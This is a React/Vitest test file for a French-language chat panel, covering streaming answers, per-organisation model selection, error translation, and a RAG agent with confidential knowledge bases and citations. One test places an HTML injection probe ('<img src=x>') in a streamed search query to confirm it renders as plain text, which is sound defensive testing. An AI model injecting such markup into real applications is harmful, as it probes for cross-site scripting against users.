import { cleanup, fireEvent, render, screen, within } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import {
  type CatalogModel,
  type Citation,
  type Permission,
  type UsableModels,
  setCsrfToken,
} from '../../lib/api'
import { OpenMyDriveProvider } from '../../lib/driveNavigation'
import {
  ANSWER_CUT,
  DRIVE_NOTICE_MESSAGES,
  OUTCOME_MESSAGES,
  STOPPED_BY_LIMIT,
  messageFor,
  partialAccessMessage,
} from '../../lib/errors'
import { FIVE_SOURCES } from '../../test/analysis'
import {
  CHARTED,
  CHARTED_BLOCKS,
  FORMED,
  RAW,
  RAW_TYPED,
  expectChart,
  expectClosedSources,
  expectFormed,
} from '../../test/answer'
import { ADD_RAG, added, attachment, listed, pdf } from '../../test/attachments'
import { openAdd } from '../../test/composer'
import { type Handler, apiError, calls, callsTo, json, jsonResponse, mockFetch, sse } from '../../test/fetch'
import {
  AGENT_JURIDIQUE,
  GEMINI_MODEL,
  GUEST_PERMISSIONS,
  KB_CONTRATS,
  KB_RH,
  MY_LIMIT_REACHED,
  OPUS_MODEL,
  OWNER_PERMISSIONS,
  QWEN_MODEL,
  USABLE_DEFAULT_ONLY,
  refusedByLimit,
} from '../../test/fixtures'
import { ChatPanel } from './ChatPanel'

const ORG = 'org-acme'
const THREAD = '6f1c1a52-8a52-4f55-9a3e-7f1f6b1d2c11'
const MEMBER: Permission[] = ['agents:use', 'organization:leave', 'organization:read']
const GUEST: Permission[] = ['organization:leave', 'organization:read']
const NO_AGENT = "Aucun assistant ne vous est partagé pour l'instant."
const AGENTS = json([
  { name: 'assistant', description: 'General assistant' },
  { name: 'researcher', description: 'Research' },
])
const STREAM = 'POST /api/agents/assistant/stream'
const MODELS = 'GET /api/agents/assistant/models'
const BOTH: UsableModels = {
  models: [OPUS_MODEL, GEMINI_MODEL],
  default_model_id: OPUS_MODEL.id,
  confidential_scope: false,
  not_permitted_for_confidential: [],
}

const ref = (m: CatalogModel) => ({ id: m.id, display_name: m.display_name, provider: m.provider })
const metadata = (model: CatalogModel = OPUS_MODEL) =>
  `event: metadata\ndata: ${JSON.stringify({ thread_id: THREAD, model: ref(model) })}\n\n`

const answer = (text: string, model: CatalogModel = OPUS_MODEL) =>
  sse(
    metadata(model) +
      `event: token\ndata: {"text":"${text.slice(0, 3)}"}\n\n` +
      `event: token\ndata: {"text":"${text.slice(3)}"}\n\n` +
      'event: done\ndata: {}\n\n',
  )

/** The chat's backend: agents, usable models (default only, unless given), and the stream. */
function chatBackend(routes: Record<string, Handler | Handler[]>) {
  return mockFetch({
    'GET /api/agents': AGENTS,
    'GET /api/tool-servers': json({ available: false, servers: [] }),
    [MODELS]: json(USABLE_DEFAULT_ONLY),
    ...routes,
  })
}

const sendButton = () => screen.getByRole('button', { name: 'Envoyer' })

async function send(text: string) {
  await userEvent.type(screen.getByLabelText('Message'), text)
  // The usable models are loaded before a new conversation can start.
  await vi.waitFor(() => expect(sendButton()).toBeEnabled())
  await userEvent.click(sendButton())
}

beforeEach(() => setCsrfToken('csrf-1'))
afterEach(() => {
  setCsrfToken(null)
  vi.restoreAllMocks()
})

describe('ChatPanel', () => {
  it('assistant : mis en forme dès qu’il arrive, utilisable une fois terminé (spec 025, AC-14)', async () => {
    const stream = controlledStream()
    chatBackend({ [STREAM]: stream.handler })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await screen.findByLabelText('Message')
    await send(RAW_TYPED)
    // Its question stays as it was typed.
    expect(await screen.findByRole('heading', { name: RAW })).toBeInTheDocument()

    const text = '## Délais\n\nVoir [le guide](https://guide.example/) [1].'
    stream.push(metadata() + ev('token', { text }))
    expect(await screen.findByRole('heading', { name: 'Délais' })).toBeInTheDocument()
    expect(screen.queryByRole('button', { name: 'le guide' })).not.toBeInTheDocument()

    stream.push(DONE)
    stream.end()
    expect(await screen.findByRole('button', { name: 'le guide' })).toBeInTheDocument()
    // The assistant has no source.
    expect(screen.queryByRole('button', { name: /source/ })).not.toBeInTheDocument()
  })

  it('streams the assistant answer into the conversation', async () => {
    const spy = chatBackend({ [STREAM]: answer('Bonjour') })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    expect(await screen.findByRole('combobox', { name: 'Assistant' })).toHaveValue('assistant')

    await send('Salut')

    expect(await screen.findByText('Bonjour')).toBeInTheDocument()
    expect(screen.getByText('Salut')).toBeInTheDocument()
    const [list] = callsTo(spy, 'GET /api/agents')
    expect(list.headers.get('X-Organization-Id')).toBe(ORG)
    expect(callsTo(spy, MODELS)[0].headers.get('X-Organization-Id')).toBe(ORG)
    const [stream] = callsTo(spy, STREAM)
    expect(stream.headers.get('X-Organization-Id')).toBe(ORG)
    expect(stream.headers.get('X-CSRF-Token')).toBe('csrf-1')
    // The model shown is the model asked for (FR-32): the server decides again (FR-17).
    expect(stream.body).toEqual({ message: 'Salut', model_id: OPUS_MODEL.id })
  })

  it('sélecteur, défaut présélectionné, détails', async () => {
    chatBackend({ [MODELS]: json(BOTH) })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)

    const picker = await screen.findByRole('combobox', { name: 'Modèle' })
    expect(picker).toHaveValue(OPUS_MODEL.id)
    const details = screen.getByRole('group', { name: 'Détails du modèle' })
    expect(details).toHaveTextContent('Fournisseur : Anthropic')
    expect(details).toHaveTextContent('Vos messages sont envoyés à Anthropic.')
    expect(details).toHaveTextContent('4 $ / 20 $ par million de tokens (entrée / sortie)')

    await userEvent.selectOptions(picker, GEMINI_MODEL.id)

    expect(screen.getByRole('group', { name: 'Détails du modèle' })).toHaveTextContent(
      'Vos messages sont envoyés à Google.',
    )
  })

  it('modèle affiché et figé après le premier message', async () => {
    const spy = chatBackend({
      [MODELS]: json(BOTH),
      [STREAM]: answer('Bonjour', GEMINI_MODEL),
    })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await userEvent.selectOptions(
      await screen.findByRole('combobox', { name: 'Modèle' }),
      GEMINI_MODEL.id,
    )

    await send('Salut')

    expect(await screen.findByText('Modèle : Gemini 3.5 Flash · Google')).toBeInTheDocument()
    expect(screen.queryByRole('combobox', { name: 'Modèle' })).not.toBeInTheDocument()
    await screen.findByText('Bonjour')
    await send('Encore')
    await vi.waitFor(() => expect(callsTo(spy, STREAM)).toHaveLength(2))
    expect(callsTo(spy, STREAM).map((c) => c.body)).toEqual([
      { message: 'Salut', model_id: GEMINI_MODEL.id },
      { message: 'Encore', thread_id: THREAD },
    ])
  })

  it('un seul modèle : pas de sélecteur', async () => {
    chatBackend({})
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)

    expect(await screen.findByText('Claude Opus 5.5')).toBeInTheDocument()
    expect(screen.queryByRole('combobox', { name: 'Modèle' })).not.toBeInTheDocument()
    expect(screen.getByRole('group', { name: 'Détails du modèle' })).toHaveTextContent(
      'Vos messages sont envoyés à Anthropic.',
    )
  })

  it('aucun modèle utilisable', async () => {
    // AC-23: the only allowed model has no tool calling, so nothing is usable for `assistant`.
    const spy = chatBackend({ [MODELS]: json({ models: [], default_model_id: null }) })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)

    expect(await screen.findByText(messageFor('no_usable_model'))).toBeInTheDocument()
    await userEvent.type(screen.getByLabelText('Message'), 'Salut{Enter}')
    expect(sendButton()).toBeDisabled()
    expect(callsTo(spy, STREAM)).toHaveLength(0)
  })

  it.each([
    ['model_not_allowed', 403, "Ce modèle n'est pas autorisé dans votre organisation."],
    [
      'conversation_model_unavailable',
      409,
      "Le modèle de cette conversation n'est plus utilisable. Démarrez une nouvelle conversation.",
    ],
    [
      'default_model_unavailable',
      409,
      'Le modèle par défaut de votre organisation est indisponible. Choisissez un autre modèle ou contactez un administrateur.',
    ],
    [
      'no_usable_model',
      409,
      "Aucun modèle n'est utilisable pour cet assistant dans votre organisation. Contactez un administrateur.",
    ],
    [
      'conversation_model_fixed',
      409,
      "Le modèle d'une conversation ne peut pas être changé. Démarrez une nouvelle conversation pour utiliser un autre modèle.",
    ],
  ] as const)('message propre à chaque refus [%s]', async (code, status, message) => {
    chatBackend({ [STREAM]: apiError(status, code, 'Raw server message.') })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await screen.findByRole('combobox', { name: 'Assistant' })

    await send('Salut')

    expect(await screen.findByRole('alert')).toHaveTextContent(message)
    expect(screen.queryByText(/Raw server message/)).not.toBeInTheDocument()
    // Refused before the stream: no conversation started, the message field stays usable.
    expect(screen.getByLabelText('Message')).toBeInTheDocument()
  })

  it('message propre à chaque refus [model_unavailable, pendant le flux]', async () => {
    chatBackend({
      [STREAM]: sse(
        metadata() +
          'event: error\ndata: {"code":"model_unavailable","message":"Provider 503 secret"}\n\n' +
          'event: done\ndata: {}\n\n',
      ),
    })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await screen.findByRole('combobox', { name: 'Assistant' })

    await send('Salut')

    expect(await screen.findByRole('alert')).toHaveTextContent(/momentanément indisponible/)
    expect(screen.queryByText(/secret/)).not.toBeInTheDocument()
  })

  it('le nom du modèle reste affiché après refus conversation_model_unavailable', async () => {
    // AC-26: the model was retired (or no longer allowed) after the conversation started.
    chatBackend({
      [MODELS]: json(BOTH),
      [STREAM]: [answer('Bonjour', GEMINI_MODEL), apiError(409, 'conversation_model_unavailable')],
    })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await userEvent.selectOptions(
      await screen.findByRole('combobox', { name: 'Modèle' }),
      GEMINI_MODEL.id,
    )
    await send('Salut')
    await screen.findByText('Bonjour')

    await send('Encore')

    expect(await screen.findByRole('alert')).toHaveTextContent(
      messageFor('conversation_model_unavailable'),
    )
    expect(screen.getByText('Modèle : Gemini 3.5 Flash · Google')).toBeInTheDocument()
    expect(screen.queryByRole('combobox', { name: 'Modèle' })).not.toBeInTheDocument()
  })

  it('model_unavailable nomme le modèle', async () => {
    chatBackend({
      [MODELS]: json(BOTH),
      [STREAM]: sse(
        metadata(GEMINI_MODEL) +
          'event: error\ndata: {"code":"model_unavailable","message":"x"}\n\n' +
          'event: done\ndata: {}\n\n',
      ),
    })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await userEvent.selectOptions(
      await screen.findByRole('combobox', { name: 'Modèle' }),
      GEMINI_MODEL.id,
    )

    await send('Salut')

    expect(await screen.findByRole('alert')).toHaveTextContent(
      'Le modèle Gemini 3.5 Flash est momentanément indisponible. Réessayez, ou choisissez un autre modèle.',
    )
  })

  const failed = (model: CatalogModel, code = 'model_unavailable', before = '') =>
    sse(metadata(model) + before + ev('error', { code, message: 'x' }) + DONE)

  it('après une panne, un clic redemande la même chose, au même modèle (spec 058, AC-4)', async () => {
    const spy = chatBackend({ [MODELS]: json(BOTH), [STREAM]: [failed(OPUS_MODEL), answer('Bonjour')] })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await screen.findByRole('combobox', { name: 'Modèle' })
    await send('Salut')
    await userEvent.click(await screen.findByRole('button', { name: 'Réessayer' }))

    expect(await screen.findByText('Bonjour')).toBeInTheDocument()
    expect(screen.getAllByRole('heading', { name: 'Salut' })).toHaveLength(1)
    expect(screen.queryByRole('alert')).not.toBeInTheDocument()
    expect(callsTo(spy, STREAM)[1].body).toEqual({ message: 'Salut', thread_id: THREAD })
  })

  it('ou à un autre modèle, dans une nouvelle conversation', async () => {
    const spy = chatBackend({
      [MODELS]: json(BOTH),
      [STREAM]: [failed(OPUS_MODEL), answer('Bonjour', GEMINI_MODEL)],
    })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await screen.findByRole('combobox', { name: 'Modèle' })
    await send('Salut')
    await userEvent.click(
      await screen.findByRole('button', { name: `Essayer avec ${GEMINI_MODEL.display_name} · Google` }),
    )
    expect(await screen.findByText('Bonjour')).toBeInTheDocument()
    expect(screen.getAllByRole('heading', { name: 'Salut' })).toHaveLength(1)
    expect(callsTo(spy, STREAM)[1].body).toEqual({ message: 'Salut', model_id: GEMINI_MODEL.id })
  })

  it('une action peut-être déjà partie n’est jamais proposée une seconde fois', async () => {
    const action = ev('external_call', { call_id: 'c1', tool: 'create', kind: 'action', status: 'sent', arguments: [] })
    chatBackend({ [MODELS]: json(BOTH), [STREAM]: failed(OPUS_MODEL, 'agent_error', action) })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await screen.findByRole('combobox', { name: 'Modèle' })
    await send('Salut')
    await screen.findByRole('alert')
    expect(screen.queryByRole('button', { name: 'Réessayer' })).not.toBeInTheDocument()
  })

  it('Nouveau recharge les modèles utilisables', async () => {
    const spy = chatBackend({
      [MODELS]: [json(USABLE_DEFAULT_ONLY), json(BOTH)],
      [STREAM]: answer('Bonjour'),
    })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await screen.findByRole('combobox', { name: 'Assistant' })
    await send('Salut')
    expect(await screen.findByText('Modèle : Claude Opus 5.5 · Anthropic')).toBeInTheDocument()

    await userEvent.click(screen.getByRole('button', { name: 'Nouveau' }))

    // Bob allowed Gemini meanwhile: the new conversation offers it.
    const picker = await screen.findByRole('combobox', { name: 'Modèle' })
    expect(within(picker).getAllByRole('option')).toHaveLength(2)
    expect(screen.queryByText('Modèle : Claude Opus 5.5 · Anthropic')).not.toBeInTheDocument()
    expect(callsTo(spy, MODELS)).toHaveLength(2)
  })

  it('guest sees no shared agent message', () => {
    const spy = vi.spyOn(globalThis, 'fetch')

    render(<ChatPanel orgId={ORG} permissions={GUEST} />)

    expect(screen.getByText(NO_AGENT)).toBeInTheDocument()
    expect(screen.queryByLabelText('Message')).not.toBeInTheDocument()
    expect(screen.queryByRole('alert')).not.toBeInTheDocument()
    expect(spy).not.toHaveBeenCalled()
  })

  it('403 on agents shows the same message', async () => {
    mockFetch({ 'GET /api/agents': apiError(403, 'permission_denied') })
    const { unmount } = render(<ChatPanel orgId={ORG} permissions={MEMBER} />)

    expect(await screen.findByText(NO_AGENT)).toBeInTheDocument()
    expect(screen.queryByRole('alert')).not.toBeInTheDocument()
    unmount()
    vi.restoreAllMocks()

    // Demoted to Guest since the page was loaded (FR-26): refused before the stream opens.
    chatBackend({ [STREAM]: apiError(403, 'permission_denied') })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await screen.findByRole('combobox', { name: 'Assistant' })
    await send('Salut')

    expect(await screen.findByText(NO_AGENT)).toBeInTheDocument()
    expect(screen.queryByLabelText('Message')).not.toBeInTheDocument()
  })

  it('reuses the server thread_id', async () => {
    const spy = chatBackend({ [STREAM]: answer('Bonjour') })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await screen.findByRole('combobox', { name: 'Assistant' })

    await send('Salut')
    await screen.findByText('Bonjour')
    await send('Encore')
    await vi.waitFor(() => expect(callsTo(spy, STREAM)).toHaveLength(2))

    const [first, second] = callsTo(spy, STREAM)
    expect(first.body).toEqual({ message: 'Salut', model_id: OPUS_MODEL.id })
    expect(second.body).toEqual({ message: 'Encore', thread_id: THREAD })

    await userEvent.click(screen.getByRole('button', { name: 'Nouveau' }))
    await send('Nouvelle')
    await vi.waitFor(() => expect(callsTo(spy, STREAM)).toHaveLength(3))
    expect(callsTo(spy, STREAM)[2].body).toEqual({
      message: 'Nouvelle',
      model_id: OPUS_MODEL.id,
    })
  })

  it('starts a new conversation with another agent', async () => {
    const spy = chatBackend({
      [STREAM]: answer('Bonjour'),
      'GET /api/agents/researcher/models': json(USABLE_DEFAULT_ONLY),
      'POST /api/agents/researcher/stream': answer('Résultat'),
    })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await screen.findByRole('combobox', { name: 'Assistant' })
    await send('Salut')
    await screen.findByText('Bonjour')

    await userEvent.selectOptions(screen.getByRole('combobox', { name: 'Assistant' }), 'researcher')

    expect(screen.queryByText('Bonjour')).not.toBeInTheDocument()
    await send('Cherche')
    expect(await screen.findByText('Résultat')).toBeInTheDocument()
    expect(callsTo(spy, 'GET /api/agents/researcher/models')).toHaveLength(1)
    expect(callsTo(spy, 'POST /api/agents/researcher/stream')[0].body).toEqual({
      message: 'Cherche',
      model_id: OPUS_MODEL.id,
    })
  })

  it('shows translated errors, never the raw server message', async () => {
    chatBackend({
      [STREAM]: [
        sse(
          metadata() +
            'event: error\ndata: {"message":"RateLimitError: secret details"}\n\n' +
            'event: done\ndata: {}\n\n',
        ),
        apiError(404, 'conversation_not_found'),
      ],
    })
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    await screen.findByRole('combobox', { name: 'Assistant' })

    await send('Salut')
    expect(await screen.findByRole('alert')).toHaveTextContent(
      "L'assistant a rencontré une erreur. Réessayez.",
    )
    expect(screen.queryByText(/secret details/)).not.toBeInTheDocument()

    await send('Encore')
    expect(await screen.findByRole('alert')).toHaveTextContent(
      'Cette conversation est introuvable. Commencez-en une nouvelle.',
    )
  })

  it('shows the empty and error states of the agent list', async () => {
    mockFetch({ 'GET /api/agents': json([]) })
    const { unmount } = render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    expect(screen.getByText('Chargement des assistants…')).toBeInTheDocument()
    expect(await screen.findByText('Aucun assistant disponible.')).toBeInTheDocument()
    unmount()
    vi.restoreAllMocks()

    vi.spyOn(globalThis, 'fetch').mockRejectedValue(new TypeError('Failed to fetch'))
    render(<ChatPanel orgId={ORG} permissions={MEMBER} />)
    expect(await screen.findByRole('alert')).toHaveTextContent('Le serveur est injoignable.')
  })
})

// --- Spec 004: the RAG agent ---------------------------------------------------------------------

const RAG_STREAM = 'POST /api/agents/rag/stream'
const RAG_MODELS = 'GET /api/agents/rag/models'
const KB_LIST = 'GET /api/knowledge-bases'
const MSG_ID = '0b9d2f5e-3c1a-4d7e-9f00-1a2b3c4d5e6f'
const citationRoute = (n: number) =>
  `GET /api/conversations/${THREAD}/messages/${MSG_ID}/citations/${n}`
const ALICE: Permission[] = ['agents:use', 'knowledge_bases:use', 'organization:leave', 'organization:read']
const RAG_AGENTS = json([
  { name: 'assistant', description: 'General assistant' },
  { name: 'rag', description: 'Answers from your documents' },
])
/** « RH » is confidential: Acme permits only the local model for it (AC-84). */
const CONFIDENTIAL: UsableModels = {
  models: [QWEN_MODEL],
  default_model_id: null,
  confidential_scope: true,
  not_permitted_for_confidential: [OPUS_MODEL],
}
const STANDARD: UsableModels = {
  models: [OPUS_MODEL, QWEN_MODEL],
  default_model_id: OPUS_MODEL.id,
  confidential_scope: false,
  not_permitted_for_confidential: [],
}

const ev = (event: string, data: unknown) => `event: ${event}\ndata: ${JSON.stringify(data)}\n\n`
const ragMetadata = ev('metadata', { thread_id: THREAD, model: ref(QWEN_MODEL) })
const STEPS =
  ev('step', { name: 'retrieval', status: 'start' }) +
  ev('step', { name: 'retrieval', status: 'end', passages: 6, documents: 2 }) +
  ev('step', { name: 'generation' })
const VERIFICATION = ev('step', { name: 'verification' })
const DONE = ev('done', {})
/** The streamed draft: the raw text of the model, with its raw markers. */
const DRAFT = ev('token', { text: 'Le préavis est de ' }) + ev('token', { text: 'trois mois [a1b2c3d4].' })
const CITATION_1: Citation = {
  n: 1,
  chunk_id: 'a1b2c3d4-0000-4000-8000-000000000001',
  document_id: 'doc-conges',
  document_name: 'Politique-conges.pdf',
  knowledge_base_id: KB_RH.id,
  knowledge_base_name: KB_RH.name,
  address: { location_kind: 'page', page_start: 4, page_end: 4, heading_path: ['Préavis'] },
  text: 'Le préavis de départ est de trois mois.',
  drive_path: null,
}
const final = (extra: Record<string, unknown> = {}) =>
  ev('final', {
    text: 'Le préavis est de 3 mois [1].',
    outcome: 'answered',
    citations: [CITATION_1],
    message_id: MSG_ID,
    ...extra,
  })
const ANSWERED = sse(ragMetadata + STEPS + DRAFT + VERIFICATION + final() + DONE)

/** The chat's backend for Alice: the agents, her bases, the usable models of each scope. */
function ragBackend(routes: Record<string, Handler | Handler[]>) {
  return mockFetch({
    'GET /api/agents': RAG_AGENTS,
    'GET /api/tool-servers': json({ available: false, servers: [] }),
    [MODELS]: json(USABLE_DEFAULT_ONLY),
    [KB_LIST]: json([KB_RH, KB_CONTRATS]),
    [RAG_MODELS]: (call) =>
      json(call.query.getAll('knowledge_base_ids').includes(KB_RH.id) ? CONFIDENTIAL : STANDARD)(
        call,
      ),
    ...routes,
  })
}

const basesOffered = () => screen.queryByRole('group', { name: 'Bases de la conversation' })
const basesGroup = () => screen.getByRole('group', { name: 'Bases de la conversation' })

async function openRag(openMyDrive: (() => void) | null = null) {
  render(
    <OpenMyDriveProvider value={openMyDrive}>
      <ChatPanel orgId={ORG} permissions={ALICE} />
    </OpenMyDriveProvider>,
  )
  await userEvent.selectOptions(await screen.findByRole('combobox', { name: 'Assistant' }), 'rag')
  await screen.findByRole('group', { name: 'Bases de la conversation' })
}

async function chooseBase(name: string) {
  await userEvent.click(within(basesGroup()).getByRole('checkbox', { name: new RegExp(`^${name} `) }))
}

/** A stream answered piece by piece by the test, to look at the screen between the events. */
function controlledStream() {
  const encoder = new TextEncoder()
  let controller: ReadableStreamDefaultController<Uint8Array> | null = null
  const body = new ReadableStream<Uint8Array>({ start: (c) => void (controller = c) })
  const control = () => {
    if (controller === null) throw new Error('The stream was not started.')
    return controller
  }
  return {
    handler: (): Response =>
      new Response(body, { status: 200, headers: { 'Content-Type': 'text/event-stream' } }),
    push: (text: string) => control().enqueue(encoder.encode(text)),
    end: () => control().close(),
  }
}

describe('ChatPanel — agent RAG (spec 004)', () => {
  it('montre la question cherchée en texte et vide le brouillon avant la seconde réponse', async () => {
    // Spec 008, AC-4: text only, never HTML; the first draft leaves the screen.
    const stream = controlledStream()
    ragBackend({ [RAG_STREAM]: stream.handler })
    await openRag()
    await chooseBase('RH')
    await userEvent.type(screen.getByLabelText('Message'), 'Et pour le Sud ?')
    await vi.waitFor(() => expect(sendButton()).toBeEnabled())
    await userEvent.click(sendButton())

    const searched = 'Préavis du contrat <img src=x> Sud ?'
    stream.push(
      ragMetadata +
        ev('step', { name: 'contextualization' }) +
        ev('step', { name: 'retrieval', status: 'start', query: searched }) +
        ev('step', { name: 'generation' }) +
        ev('token', { text: '[NOT_FOUND] Rien trouvé.' }),
    )
    expect(await screen.findByText(/Rien trouvé/)).toBeInTheDocument()
    const steps = screen.getByRole('list', { name: 'Étapes' })
    expect(within(steps).getByText('Compréhension de la question')).toBeInTheDocument()
    expect(within(steps).getByText(`Recherche : ${searched}`)).toBeInTheDocument()
    expect(document.querySelector('img')).toBeNull()

    stream.push(ev('step', { name: 'rephrasing' }))
    expect(await within(steps).findByText('Nouvelle formulation')).toBeInTheDocument()
    expect(screen.queryByText(/Rien trouvé/)).not.toBeInTheDocument()

    stream.push(final({ searched_question: searched }) + DONE)
    stream.end()
    expect(await screen.findByText(/Le préavis est de 3 mois/)).toBeInTheDocument()
  })

  it('assistant RAG : bases lisibles, modèle local seul et explication, sources numérotées ouvrables', async () => {
    // AC-84.
    const spy = ragBackend({
      [RAG_STREAM]: ANSWERED,
      [citationRoute(1)]: json({
        status: 'available',
        citation: { ...CITATION_1, text: 'Passage relu : le préavis de départ est de trois mois.' },
      }),
    })
    await openRag()

    // Only Alice's bases (all readable), none chosen; no model asked before a base is chosen.
    const boxes = within(basesGroup()).getAllByRole('checkbox')
    expect(boxes).toHaveLength(2)
    for (const b of boxes) expect(b).not.toBeChecked()
    expect(within(basesGroup()).getByRole('checkbox', { name: 'RH (Confidentiel)' })).toBeInTheDocument()
    expect(within(basesGroup()).getByRole('checkbox', { name: 'Contrats (Standard)' })).toBeInTheDocument()
    expect(screen.getByText("Choisissez d'abord les bases de la conversation.")).toBeInTheDocument()
    expect(callsTo(spy, RAG_MODELS)).toHaveLength(0)
    await userEvent.type(screen.getByLabelText('Message'), 'Quel préavis ?')
    expect(sendButton()).toBeDisabled()

    await chooseBase('RH')

    // The local model only, with the explanation of FR-70.
    expect(await screen.findByText('Qwen3 1.7B (local)')).toBeInTheDocument()
    expect(screen.queryByRole('combobox', { name: 'Modèle' })).not.toBeInTheDocument()
    expect(
      screen.getByText(
        "Claude Opus 5.5 n'est pas permis pour les bases confidentielles dans votre organisation.",
      ),
    ).toBeInTheDocument()
    expect(callsTo(spy, RAG_MODELS)[0].query.getAll('knowledge_base_ids')).toEqual([KB_RH.id])

    await vi.waitFor(() => expect(sendButton()).toBeEnabled())
    await userEvent.click(sendButton())

    expect(await screen.findByText(/Le préavis est de 3 mois/)).toBeInTheDocument()
    const [stream] = callsTo(spy, RAG_STREAM)
    expect(stream.body).toEqual({
      message: 'Quel préavis ?',
      model_id: QWEN_MODEL.id,
      knowledge_base_ids: [KB_RH.id],
    })
    expect(stream.headers.get('X-Organization-Id')).toBe(ORG)
    // The conversation started: its bases and its model are shown, fixed.
    expect(screen.getByText('Bases : RH')).toBeInTheDocument()
    expect(screen.getByText('Modèle : Qwen3 1.7B (local) · Local (Ollama)')).toBeInTheDocument()
    expect(screen.queryByRole('group', { name: 'Bases de la conversation' })).not.toBeInTheDocument()

    // Numbered citations, opened on the passage (asked to the server at each opening).
    await userEvent.click(screen.getByRole('button', { name: 'Sources (1)' }))
    const list = screen.getByRole('region', { name: 'Sources (1)' })
    expect(within(list).getByText('Politique-conges.pdf')).toBeInTheDocument()
    await userEvent.click(within(list).getByRole('button', { name: 'Source 1 Préavis › page 4' }))
    const region = await screen.findByRole('region', { name: 'Source 1' })
    expect(
      await within(region).findByText('Passage relu : le préavis de départ est de trois mois.'),
    ).toBeInTheDocument()
    expect(within(region).getByText('Préavis › page 4')).toBeInTheDocument()
    await userEvent.click(screen.getByRole('button', { name: 'Ouvrir la source 1' }))
    await vi.waitFor(() => expect(callsTo(spy, citationRoute(1))).toHaveLength(2))
    expect(callsTo(spy, citationRoute(1))[0].headers.get('X-Organization-Id')).toBe(ORG)
  })

  it('bases et modèle figés après le premier message', async () => {
    const spy = ragBackend({ [RAG_STREAM]: [ANSWERED, ANSWERED] })
    await openRag()
    await chooseBase('Contrats')
    await chooseBase('RH')
    await screen.findByText('Qwen3 1.7B (local)')

    await send('Quel préavis ?')
    await screen.findByText('Bases : RH, Contrats')
    await send('Et pour un cadre ?')
    await vi.waitFor(() => expect(callsTo(spy, RAG_STREAM)).toHaveLength(2))

    expect(callsTo(spy, RAG_STREAM).map((c) => c.body)).toEqual([
      {
        message: 'Quel préavis ?',
        model_id: QWEN_MODEL.id,
        knowledge_base_ids: [KB_CONTRATS.id, KB_RH.id],
      },
      { message: 'Et pour un cadre ?', thread_id: THREAD },
    ])
  })

  it('le texte diffusé est remplacé par la réponse vérifiée', async () => {
    // AC-60 with the case of AC-53: facts without any valid citation.
    const stream = controlledStream()
    ragBackend({ [RAG_STREAM]: stream.handler })
    await openRag()
    await chooseBase('Contrats')
    await screen.findByRole('combobox', { name: 'Modèle' })

    await send('Quel est le chiffre d’affaires ?')
    stream.push(
      ragMetadata +
        STEPS +
        ev('token', { text: "Le chiffre d'affaires est de " }) +
        ev('token', { text: '12 millions [a1b2c3d4].' }),
    )

    // While it streams, the draft is shown as it comes.
    expect(
      await screen.findByText("Le chiffre d'affaires est de 12 millions [a1b2c3d4]."),
    ).toBeInTheDocument()

    stream.push(VERIFICATION + final({ text: '', outcome: 'no_source', citations: [] }) + DONE)
    stream.end()

    expect(await screen.findByText(OUTCOME_MESSAGES.no_source)).toBeInTheDocument()
    expect(
      "Je n'ai pas trouvé de source vérifiable pour répondre à cette question.",
    ).toBe(OUTCOME_MESSAGES.no_source)
    expect(screen.queryByText(/12 millions/)).not.toBeInTheDocument()
    expect(screen.queryByRole('button', { name: /^Sources/ })).not.toBeInTheDocument()
    expect(screen.queryByRole('alert')).not.toBeInTheDocument()
  })

  it('Sources (5), liste fermée ; aucun bouton avec l’assistant', async () => {
    ragBackend({
      [RAG_STREAM]: sse(ragMetadata + STEPS + final({ citations: FIVE_SOURCES }) + DONE),
      [STREAM]: answer('Trois mois [1].'),
    })
    render(<ChatPanel orgId={ORG} permissions={ALICE} />)
    await screen.findByLabelText('Message')
    await send('Quel préavis ?')
    await screen.findByRole('button', { name: 'Copier la réponse' })
    expect(screen.queryByRole('button', { name: /source/i })).not.toBeInTheDocument()

    await userEvent.selectOptions(screen.getByRole('combobox', { name: 'Assistant' }), 'rag')
    await screen.findByRole('group', { name: 'Bases de la conversation' })
    await chooseBase('RH')
    await screen.findByText('Qwen3 1.7B (local)')
    await send('Quel préavis ?')
    await screen.findByText(/Le préavis est de 3 mois/)
    expectClosedSources(document.body)
  })

  it('Voir en graphique ; aucun avec l’assistant (spec 027, AC-1)', async () => {
    const text = CHARTED
    ragBackend({
      [RAG_STREAM]: sse(ragMetadata + final({ text, blocks: CHARTED_BLOCKS }) + DONE),
      // Were its answer to hold the same table, and even a block.
      [STREAM]: sse(metadata() + ev('token', { text, blocks: CHARTED_BLOCKS }) + DONE),
    })
    render(<ChatPanel orgId={ORG} permissions={ALICE} />)
    await screen.findByLabelText('Message')
    await send('Quels loyers ?')
    await screen.findByRole('button', { name: 'Copier la réponse' })
    expect(screen.getByRole('table')).toBeInTheDocument()
    expect(screen.queryByRole('button', { name: /^Voir/ })).not.toBeInTheDocument()

    await userEvent.selectOptions(screen.getByRole('combobox', { name: 'Assistant' }), 'rag')
    await screen.findByRole('group', { name: 'Bases de la conversation' })
    await chooseBase('RH')
    await screen.findByText('Qwen3 1.7B (local)')
    await send('Quels loyers ?')
    await expectChart(document.body)
  })

  it('même affichage ; question, passage et nom en texte brut (spec 025, AC-1)', async () => {
    const citation = { ...CITATION_1, document_name: RAW, text: RAW }
    ragBackend({
      [RAG_STREAM]: sse(
        ragMetadata + STEPS + VERIFICATION + final({ text: FORMED, citations: [citation] }) + DONE,
      ),
      [citationRoute(1)]: json({ status: 'available', citation }),
    })
    await openRag()
    await chooseBase('RH')
